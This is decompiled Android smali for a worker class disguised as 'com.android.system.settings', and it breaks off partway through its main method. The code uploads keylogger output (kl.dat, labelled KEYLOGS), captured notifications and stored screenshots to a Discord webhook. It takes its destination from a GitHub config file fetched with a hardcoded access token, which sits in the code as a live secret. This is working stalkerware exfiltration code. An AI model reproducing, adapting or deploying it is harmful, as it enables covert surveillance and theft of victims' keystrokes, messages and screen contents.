###### Class com.android.system.settings.LogUploadWorker (com.android.system.settings.LogUploadWorker)
.class public Lcom/android/system/settings/LogUploadWorker;
.super Landroidx/work/Worker;
.source "LogUploadWorker.java"


# static fields
.field private static final BACKUP_URL:Ljava/lang/String; = "https://discord.com/api/webhooks/1459993642037936343/5YVRXuRMcerj5rCSJ_0DEgPZ82Dy-o-LsterRYBZjLQAkC37P22-C4aEmHRZ98tAMuDa"

.field private static final CONFIG_URL:Ljava/lang/String; = "https://raw.githubusercontent.com/thatoneguy567/vxkl/main/config.txt"

.field private static final GITHUB_TOKEN:Ljava/lang/String; = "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"

.field private static final KEYLOG_FILE:Ljava/lang/String; = "kl.dat"

.field private static final NOTIF_FILE:Ljava/lang/String; = "nf.dat"

.field private static final PAYLOAD_LIMIT:I = 0x708

.field private static final TAG:Ljava/lang/String; = "LogUploadWorker"


# direct methods
.method public constructor <init>(Landroid/content/Context;Landroidx/work/WorkerParameters;)V
    .registers 3

    .line 33
    invoke-direct {p0, p1, p2}, Landroidx/work/Worker;-><init>(Landroid/content/Context;Landroidx/work/WorkerParameters;)V

    return-void
.end method

.method private fetchWebhookUrl()Ljava/lang/String;
    .registers 8

    const-string v0, "https://raw.githubusercontent.com/thatoneguy567/vxkl/main/config.txt?t="

    const/4 v1, 0x0

    .line 122
    :try_start_3
    new-instance v2, Ljava/net/URL;

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v4

    invoke-virtual {v3, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v2, v0}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    .line 123
    invoke-virtual {v2}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v0

    check-cast v0, Ljava/net/HttpURLConnection;
    :try_end_1e
    .catch Ljava/lang/Exception; {:try_start_3 .. :try_end_1e} :catch_7b
    .catchall {:try_start_3 .. :try_end_1e} :catchall_71

    .line 124
    :try_start_1e
    const-string v2, "Authorization"

    const-string v3, "token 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"

    invoke-virtual {v0, v2, v3}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V

    .line 125
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getResponseCode()I

    move-result v2

    const/16 v3, 0xc8

    if-ne v2, v3, :cond_6a

    .line 126
    new-instance v2, Ljava/io/BufferedReader;

    new-instance v3, Ljava/io/InputStreamReader;

    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;

    move-result-object v4

    invoke-direct {v3, v4}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;)V

    invoke-direct {v2, v3}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V
    :try_end_3b
    .catch Ljava/lang/Exception; {:try_start_1e .. :try_end_3b} :catch_6f
    .catchall {:try_start_1e .. :try_end_3b} :catchall_6d

    .line 128
    :cond_3b
    :try_start_3b
    invoke-virtual {v2}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object v3

    if-eqz v3, :cond_5c

    .line 129
    const-string v4, "webhook="

    invoke-virtual {v3, v4}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v4

    if-eqz v4, :cond_3b

    const/16 v4, 0x8

    invoke-virtual {v3, v4}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v3
    :try_end_53
    .catchall {:try_start_3b .. :try_end_53} :catchall_60

    .line 131
    :try_start_53
    invoke-virtual {v2}, Ljava/io/BufferedReader;->close()V
    :try_end_56
    .catch Ljava/lang/Exception; {:try_start_53 .. :try_end_56} :catch_6f
    .catchall {:try_start_53 .. :try_end_56} :catchall_6d

    if-eqz v0, :cond_5b

    .line 135
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V

    :cond_5b
    return-object v3

    .line 131
    :cond_5c
    :try_start_5c
    invoke-virtual {v2}, Ljava/io/BufferedReader;->close()V
    :try_end_5f
    .catch Ljava/lang/Exception; {:try_start_5c .. :try_end_5f} :catch_6f
    .catchall {:try_start_5c .. :try_end_5f} :catchall_6d

    goto :goto_6a

    :catchall_60
    move-exception v3

    .line 126
    :try_start_61
    invoke-virtual {v2}, Ljava/io/BufferedReader;->close()V
    :try_end_64
    .catchall {:try_start_61 .. :try_end_64} :catchall_65

    goto :goto_69

    :catchall_65
    move-exception v2

    :try_start_66
    invoke-virtual {v3, v2}, Ljava/lang/Throwable;->addSuppressed(Ljava/lang/Throwable;)V

    :goto_69
    throw v3
    :try_end_6a
    .catch Ljava/lang/Exception; {:try_start_66 .. :try_end_6a} :catch_6f
    .catchall {:try_start_66 .. :try_end_6a} :catchall_6d

    :cond_6a
    :goto_6a
    if-eqz v0, :cond_82

    goto :goto_7f

    :catchall_6d
    move-exception v1

    goto :goto_75

    :catch_6f
    nop

    goto :goto_7d

    :catchall_71
    move-exception v0

    move-object v6, v1

    move-object v1, v0

    move-object v0, v6

    :goto_75
    if-eqz v0, :cond_7a

    .line 135
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V

    .line 136
    :cond_7a
    throw v1

    :catch_7b
    nop

    move-object v0, v1

    :goto_7d
    if-eqz v0, :cond_82

    .line 135
    :goto_7f
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V

    :cond_82
    return-object v1
.end method

.method private sync(Ljava/lang/String;Ljava/lang/String;)Z
    .registers 10

    const-string v0, "```\n"

    const/4 v1, 0x1

    if-eqz p1, :cond_9a

    .line 141
    invoke-virtual {p1}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-eqz v2, :cond_11

    goto/16 :goto_9a

    :cond_11
    const/4 v2, 0x0

    const/4 v3, 0x0

    .line 145
    :try_start_13
    new-instance v4, Lorg/json/JSONObject;

    invoke-direct {v4}, Lorg/json/JSONObject;-><init>()V

    .line 146
    const-string v5, "content"

    new-instance v6, Ljava/lang/StringBuilder;

    invoke-direct {v6, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v6, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\n```"

    invoke-virtual {v6, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v4, v5, p1}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 147
    invoke-virtual {v4}, Lorg/json/JSONObject;->toString()Ljava/lang/String;

    move-result-object p1

    sget-object v0, Ljava/nio/charset/StandardCharsets;->UTF_8:Ljava/nio/charset/Charset;

    invoke-virtual {p1, v0}, Ljava/lang/String;->getBytes(Ljava/nio/charset/Charset;)[B

    move-result-object p1

    .line 148
    new-instance v0, Ljava/net/URL;

    invoke-direct {v0, p2}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    .line 149
    invoke-virtual {v0}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object p2

    check-cast p2, Ljava/net/HttpURLConnection;
    :try_end_43
    .catch Ljava/lang/Exception; {:try_start_13 .. :try_end_43} :catch_86
    .catchall {:try_start_13 .. :try_end_43} :catchall_84

    .line 150
    :try_start_43
    const-string v0, "POST"

    invoke-virtual {p2, v0}, Ljava/net/HttpURLConnection;->setRequestMethod(Ljava/lang/String;)V

    .line 151
    const-string v0, "Content-Type"

    const-string v3, "application/json"

    invoke-virtual {p2, v0, v3}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V

    .line 152
    invoke-virtual {p2, v1}, Ljava/net/HttpURLConnection;->setDoOutput(Z)V

    .line 153
    invoke-virtual {p2}, Ljava/net/HttpURLConnection;->getOutputStream()Ljava/io/OutputStream;

    move-result-object v0
    :try_end_56
    .catch Ljava/lang/Exception; {:try_start_43 .. :try_end_56} :catch_81
    .catchall {:try_start_43 .. :try_end_56} :catchall_7e

    :try_start_56
    invoke-virtual {v0, p1}, Ljava/io/OutputStream;->write([B)V
    :try_end_59
    .catchall {:try_start_56 .. :try_end_59} :catchall_72

    if-eqz v0, :cond_5e

    :try_start_5b
    invoke-virtual {v0}, Ljava/io/OutputStream;->close()V

    .line 154
    :cond_5e
    invoke-virtual {p2}, Ljava/net/HttpURLConnection;->getResponseCode()I

    move-result p1
    :try_end_62
    .catch Ljava/lang/Exception; {:try_start_5b .. :try_end_62} :catch_81
    .catchall {:try_start_5b .. :try_end_62} :catchall_7e

    const/16 v0, 0xc8

    if-lt p1, v0, :cond_6b

    const/16 v0, 0x12c

    if-ge p1, v0, :cond_6b

    goto :goto_6c

    :cond_6b
    const/4 v1, 0x0

    :goto_6c
    if-eqz p2, :cond_71

    .line 160
    invoke-virtual {p2}, Ljava/net/HttpURLConnection;->disconnect()V

    :cond_71
    return v1

    :catchall_72
    move-exception p1

    if-eqz v0, :cond_7d

    .line 153
    :try_start_75
    invoke-virtual {v0}, Ljava/io/OutputStream;->close()V
    :try_end_78
    .catchall {:try_start_75 .. :try_end_78} :catchall_79

    goto :goto_7d

    :catchall_79
    move-exception v0

    :try_start_7a
    invoke-virtual {p1, v0}, Ljava/lang/Throwable;->addSuppressed(Ljava/lang/Throwable;)V

    :cond_7d
    :goto_7d
    throw p1
    :try_end_7e
    .catch Ljava/lang/Exception; {:try_start_7a .. :try_end_7e} :catch_81
    .catchall {:try_start_7a .. :try_end_7e} :catchall_7e

    :catchall_7e
    move-exception p1

    move-object v3, p2

    goto :goto_94

    :catch_81
    move-exception p1

    move-object v3, p2

    goto :goto_87

    :catchall_84
    move-exception p1

    goto :goto_94

    :catch_86
    move-exception p1

    .line 157
    :goto_87
    :try_start_87
    const-string p2, "LogUploadWorker"

    const-string v0, "Sync failed"

    invoke-static {p2, v0, p1}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I
    :try_end_8e
    .catchall {:try_start_87 .. :try_end_8e} :catchall_84

    if-eqz v3, :cond_93

    .line 160
    invoke-virtual {v3}, Ljava/net/HttpURLConnection;->disconnect()V

    :cond_93
    return v2

    :goto_94
    if-eqz v3, :cond_99

    invoke-virtual {v3}, Ljava/net/HttpURLConnection;->disconnect()V

    .line 161
    :cond_99
    throw p1

    :cond_9a
    :goto_9a
    return v1
.end method

.method private uploadFile(Ljava/io/File;Ljava/lang/String;Ljava/lang/String;)Z
    .registers 14

    .line 165
    const-string v0, "\r\n"

    .line 0
    const-string v1, "Content-Disposition: form-data; name=\"file\"; filename=\""

    const-string v2, "--"

    const-string v3, "Trigger: **"

    const-string v4, "multipart/form-data; boundary="

    .line 165
    new-instance v5, Ljava/lang/StringBuilder;

    const-string v6, "----Boundary"

    invoke-direct {v5, v6}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v6

    invoke-virtual {v5, v6, v7}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v5

    const/4 v6, 0x0

    const/4 v7, 0x0

    .line 168
    :try_start_1e
    new-instance v8, Ljava/net/URL;

    invoke-direct {v8, p3}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    .line 169
    invoke-virtual {v8}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object p3

    check-cast p3, Ljava/net/HttpURLConnection;
    :try_end_29
    .catch Ljava/lang/Exception; {:try_start_1e .. :try_end_29} :catch_114
    .catchall {:try_start_1e .. :try_end_29} :catchall_10d

    const/4 v7, 0x1

    .line 170
    :try_start_2a
    invoke-virtual {p3, v7}, Ljava/net/HttpURLConnection;->setDoOutput(Z)V

    .line 171
    const-string v8, "POST"

    invoke-virtual {p3, v8}, Ljava/net/HttpURLConnection;->setRequestMethod(Ljava/lang/String;)V

    .line 172
    const-string v8, "Content-Type"

    new-instance v9, Ljava/lang/StringBuilder;

    invoke-direct {v9, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v9, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v9}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    invoke-virtual {p3, v8, v4}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V

    .line 174
    new-instance v4, Ljava/io/DataOutputStream;

    invoke-virtual {p3}, Ljava/net/HttpURLConnection;->getOutputStream()Ljava/io/OutputStream;

    move-result-object v8

    invoke-direct {v4, v8}, Ljava/io/DataOutputStream;-><init>(Ljava/io/OutputStream;)V
    :try_end_4c
    .catch Ljava/lang/Exception; {:try_start_2a .. :try_end_4c} :catch_10a
    .catchall {:try_start_2a .. :try_end_4c} :catchall_107

    .line 176
    :try_start_4c
    new-instance v8, Ljava/lang/StringBuilder;

    invoke-direct {v8, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v8, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v8, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v8

    invoke-virtual {v4, v8}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 177
    const-string v8, "Content-Disposition: form-data; name=\"content\"\r\n\r\n"

    invoke-virtual {v4, v8}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 178
    new-instance v8, Ljava/lang/StringBuilder;

    invoke-direct {v8, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v8, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p2, "**\r\n"

    invoke-virtual {v8, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {v4, p2}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 181
    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {v4, p2}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 182
    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\"\r\n"

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {v4, p2}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 183
    const-string p2, "Content-Type: image/jpeg\r\n\r\n"

    invoke-virtual {v4, p2}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 185
    new-instance p2, Ljava/io/FileInputStream;

    invoke-direct {p2, p1}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V
    :try_end_ab
    .catchall {:try_start_4c .. :try_end_ab} :catchall_fd

    const/16 p1, 0x1000

    .line 186
    :try_start_ad
    new-array p1, p1, [B

    .line 188
    :goto_af
    invoke-virtual {p2, p1}, Ljava/io/FileInputStream;->read([B)I

    move-result v0

    const/4 v1, -0x1

    if-eq v0, v1, :cond_ba

    .line 189
    invoke-virtual {v4, p1, v6, v0}, Ljava/io/DataOutputStream;->write([BII)V
    :try_end_b9
    .catchall {:try_start_ad .. :try_end_b9} :catchall_f3

    goto :goto_af

    .line 191
    :cond_ba
    :try_start_ba
    invoke-virtual {p2}, Ljava/io/FileInputStream;->close()V

    .line 192
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1}, Ljava/lang/StringBuilder;-><init>()V

    const-string p2, "\r\n--"

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p2, "--\r\n"

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v4, p1}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 193
    invoke-virtual {v4}, Ljava/io/DataOutputStream;->flush()V
    :try_end_d9
    .catchall {:try_start_ba .. :try_end_d9} :catchall_fd

    .line 194
    :try_start_d9
    invoke-virtual {v4}, Ljava/io/DataOutputStream;->close()V

    .line 195
    invoke-virtual {p3}, Ljava/net/HttpURLConnection;->getResponseCode()I

    move-result p1

    const/16 p2, 0xc8

    if-lt p1, p2, :cond_ed

    invoke-virtual {p3}, Ljava/net/HttpURLConnection;->getResponseCode()I

    move-result p1
    :try_end_e8
    .catch Ljava/lang/Exception; {:try_start_d9 .. :try_end_e8} :catch_10a
    .catchall {:try_start_d9 .. :try_end_e8} :catchall_107

    const/16 p2, 0x12c

    if-ge p1, p2, :cond_ed

    const/4 v6, 0x1

    :cond_ed
    if-eqz p3, :cond_f2

    .line 199
    invoke-virtual {p3}, Ljava/net/HttpURLConnection;->disconnect()V

    :cond_f2
    return v6

    :catchall_f3
    move-exception p1

    .line 185
    :try_start_f4
    invoke-virtual {p2}, Ljava/io/FileInputStream;->close()V
    :try_end_f7
    .catchall {:try_start_f4 .. :try_end_f7} :catchall_f8

    goto :goto_fc

    :catchall_f8
    move-exception p2

    :try_start_f9
    invoke-virtual {p1, p2}, Ljava/lang/Throwable;->addSuppressed(Ljava/lang/Throwable;)V

    :goto_fc
    throw p1
    :try_end_fd
    .catchall {:try_start_f9 .. :try_end_fd} :catchall_fd

    :catchall_fd
    move-exception p1

    .line 174
    :try_start_fe
    invoke-virtual {v4}, Ljava/io/DataOutputStream;->close()V
    :try_end_101
    .catchall {:try_start_fe .. :try_end_101} :catchall_102

    goto :goto_106

    :catchall_102
    move-exception p2

    :try_start_103
    invoke-virtual {p1, p2}, Ljava/lang/Throwable;->addSuppressed(Ljava/lang/Throwable;)V

    :goto_106
    throw p1
    :try_end_107
    .catch Ljava/lang/Exception; {:try_start_103 .. :try_end_107} :catch_10a
    .catchall {:try_start_103 .. :try_end_107} :catchall_107

    :catchall_107
    move-exception p1

    move-object v7, p3

    goto :goto_10e

    :catch_10a
    nop

    move-object v7, p3

    goto :goto_115

    :catchall_10d
    move-exception p1

    :goto_10e
    if-eqz v7, :cond_113

    .line 199
    invoke-virtual {v7}, Ljava/net/HttpURLConnection;->disconnect()V

    .line 200
    :cond_113
    throw p1

    :catch_114
    nop

    :goto_115
    if-eqz v7, :cond_11a

    .line 199
    invoke-virtual {v7}, Ljava/net/HttpURLConnection;->disconnect()V

    :cond_11a
    return v6
.end method

.method private uploadLogFile(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V
    .registers 12

    .line 78
    new-instance v0, Ljava/io/File;

    invoke-virtual {p0}, Lcom/android/system/settings/LogUploadWorker;->getApplicationContext()Landroid/content/Context;

    move-result-object v1

    invoke-virtual {v1}, Landroid/content/Context;->getFilesDir()Ljava/io/File;

    move-result-object v1

    invoke-direct {v0, v1, p1}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 79
    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result v1

    if-eqz v1, :cond_d9

    invoke-virtual {v0}, Ljava/io/File;->length()J

    move-result-wide v1

    const-wide/16 v3, 0x0

    cmp-long v5, v1, v3

    if-nez v5, :cond_1f

    goto/16 :goto_d9

    .line 81
    :cond_1f
    new-instance v1, Ljava/io/File;

    invoke-virtual {p0}, Lcom/android/system/settings/LogUploadWorker;->getApplicationContext()Landroid/content/Context;

    move-result-object v2

    invoke-virtual {v2}, Landroid/content/Context;->getFilesDir()Ljava/io/File;

    move-result-object v2

    new-instance v3, Ljava/lang/StringBuilder;

    const-string v4, "q_"

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v4

    invoke-virtual {v3, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v4, "_"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, ".tmp"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-direct {v1, v2, v3}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 82
    invoke-virtual {v0, v1}, Ljava/io/File;->renameTo(Ljava/io/File;)Z

    move-result v2

    if-nez v2, :cond_52

    return-void

    :cond_52
    const/4 v2, 0x0

    .line 85
    :try_start_53
    new-instance v3, Ljava/io/BufferedReader;

    new-instance v4, Ljava/io/FileReader;

    invoke-direct {v4, v1}, Ljava/io/FileReader;-><init>(Ljava/io/File;)V

    invoke-direct {v3, v4}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V
    :try_end_5d
    .catch Ljava/io/IOException; {:try_start_53 .. :try_end_5d} :catch_b6

    .line 86
    :try_start_5d
    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4, p2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string p2, ":\n"

    invoke-virtual {v4, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 89
    :goto_67
    invoke-virtual {v3}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object p2

    const/4 v5, 0x1

    if-eqz p2, :cond_94

    .line 90
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->length()I

    move-result v6

    invoke-virtual {p2}, Ljava/lang/String;->length()I

    move-result v7

    add-int/2addr v6, v7

    add-int/2addr v6, v5

    const/16 v5, 0x708

    if-le v6, v5, :cond_8b

    .line 91
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v5

    invoke-direct {p0, v5, p3}, Lcom/android/system/settings/LogUploadWorker;->sync(Ljava/lang/String;Ljava/lang/String;)Z

    move-result v5

    if-nez v5, :cond_88

    const/4 v5, 0x0

    goto :goto_94

    .line 95
    :cond_88
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->setLength(I)V

    .line 97
    :cond_8b
    invoke-virtual {v4, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p2, "\n"

    invoke-virtual {v4, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto :goto_67

    :cond_94
    :goto_94
    if-eqz v5, :cond_a7

    .line 100
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->length()I

    move-result p2

    if-lez p2, :cond_a7

    .line 101
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    invoke-direct {p0, p2, p3}, Lcom/android/system/settings/LogUploadWorker;->sync(Ljava/lang/String;Ljava/lang/String;)Z

    move-result p2
    :try_end_a4
    .catchall {:try_start_5d .. :try_end_a4} :catchall_ac

    if-nez p2, :cond_a7

    const/4 v5, 0x0

    .line 105
    :cond_a7
    :try_start_a7
    invoke-virtual {v3}, Ljava/io/BufferedReader;->close()V
    :try_end_aa
    .catch Ljava/io/IOException; {:try_start_a7 .. :try_end_aa} :catch_b6

    move v2, v5

    goto :goto_ca

    :catchall_ac
    move-exception p2

    .line 85
    :try_start_ad
    invoke-virtual {v3}, Ljava/io/BufferedReader;->close()V
    :try_end_b0
    .catchall {:try_start_ad .. :try_end_b0} :catchall_b1

    goto :goto_b5

    :catchall_b1
    move-exception p3

    :try_start_b2
    invoke-virtual {p2, p3}, Ljava/lang/Throwable;->addSuppressed(Ljava/lang/Throwable;)V

    :goto_b5
    throw p2
    :try_end_b6
    .catch Ljava/io/IOException; {:try_start_b2 .. :try_end_b6} :catch_b6

    :catch_b6
    move-exception p2

    .line 106
    new-instance p3, Ljava/lang/StringBuilder;

    const-string v3, "Error reading log file: "

    invoke-direct {p3, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p3, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    const-string p3, "LogUploadWorker"

    invoke-static {p3, p1, p2}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I

    :goto_ca
    if-eqz v2, :cond_d0

    .line 111
    invoke-virtual {v1}, Ljava/io/File;->delete()Z

    goto :goto_d9

    .line 113
    :cond_d0
    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result p1

    if-nez p1, :cond_d9

    .line 114
    invoke-virtual {v1, v0}, Ljava/io/File;->renameTo(Ljava/io/File;)Z

    :cond_d9
    :goto_d9
    return-void
.end method


# virtual methods
.method public doWork()Landroidx/work/ListenableWorker$Result;
    .registers 10

    .line 39
    invoke-direct {p0}, Lcom/android/system/settings/LogUploadWorker;->fetchWebhookUrl()Ljava/lang/String;

    move-result-object v0

    if-nez v0, :cond_8

    .line 40
    const-string v0, "https://discord.com/api/webhooks/1459993642037936343/5YVRXuRMcerj5rCSJ_0DEgPZ82Dy-o-LsterRYBZjLQAkC37P22-C4aEmHRZ98tAMuDa"

    .line 42
    :cond_8
    invoke-virtual {p0}, Lcom/android/system/settings/LogUploadWorker;->getInputData()Landroidx/work/Data;

    move-result-object v1

    const-string v2, "sync_kl"

    const/4 v3, 0x1

    invoke-virtual {v1, v2, v3}, Landroidx/work/Data;->getBoolean(Ljava/lang/String;Z)Z

    move-result v1

    .line 43
    invoke-virtual {p0}, Lcom/android/system/settings/LogUploadWorker;->getInputData()Landroidx/work/Data;

    move-result-object v2

    const-string v3, "sync_nf"

    const/4 v4, 0x0

    invoke-virtual {v2, v3, v4}, Landroidx/work/Data;->getBoolean(Ljava/lang/String;Z)Z

    move-result v2

    if-eqz v1, :cond_27

    .line 45
    const-string v1, "kl.dat"

    const-string v3, "KEYLOGS"

    invoke-direct {p0, v1, v3, v0}, Lcom/android/system/settings/LogUploadWorker;->uploadLogFile(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    :cond_27
    if-eqz v2, :cond_30

    .line 46
    const-string v1, "nf.dat"

    const-string v2, "NOTIFICATIONS"

    invoke-direct {p0, v1, v2, v0}, Lcom/android/system/settings/LogUploadWorker;->uploadLogFile(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 48
    :cond_30
    new-instance v1, Ljava/io/File;

    invoke-virtual {p0}, Lcom/android/system/settings/LogUploadWorker;->getApplicationContext()Landroid/content/Context;

    move-result-object v2

    invoke-virtual {v2}, Landroid/content/Context;->getFilesDir()Ljava/io/File;

    move-result-object v2

    const-string v3, "screens"

    invoke-direct {v1, v2, v3}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 49
    invoke-virtual {v1}, Ljava/io/File;->exists()Z

    move-result v2

    if-eqz v2, :cond_91

    invoke-virtual {v1}, Ljava/io/File;->isDirectory()Z

    move-result v2

    if-eqz v2, :cond_91

    .line 50
    invoke-virtual {v1}, Ljava/io/File;->listFiles()[Ljava/io/File;

    move-result-object v1

    if-eqz v1, :cond_91

    .line 52
    array-length v2, v1

    :goto_52
    if-ge v4, v2, :cond_91

    aget-object v3, v1, v4

    .line 53
    invoke-virtual {v3}, Ljava/io/File;->isFile()Z

    move-result v5

    if-eqz v5, :cond_8e

    invoke-virtual {v3}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v5

    const-string v6, ".jpg"

